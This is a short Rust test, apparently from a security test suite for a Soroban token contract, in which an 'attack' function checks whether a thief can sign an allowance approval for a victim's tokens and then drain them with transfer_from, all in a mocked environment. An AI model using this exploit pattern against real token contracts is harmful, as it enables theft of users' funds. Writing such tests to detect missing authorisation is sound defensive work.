// The spender signs its own allowance, so it can approve itself for a victim's tokens.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (victim, thief) = (Address::generate(&env), Address::generate(&env));
    let id = env.register(Token, (victim.clone(), 100i128));
    let client = TokenClient::new(&env, &id);
    env.mock_all_auths();
    client.approve(&victim, &Address::generate(&env), &5);

    only_signer(
        &env,
        &thief,
        &id,
        "approve",
        (victim.clone(), thief.clone(), 100i128),
    );
    let _ = client.try_approve(&victim, &thief, &100);
    let args = (thief.clone(), victim.clone(), thief.clone(), 100i128);
    only_signer(&env, &thief, &id, "transfer_from", args);
    let _ = client.try_transfer_from(&thief, &victim, &thief, &100);
    client.balance(&thief) == 100
}
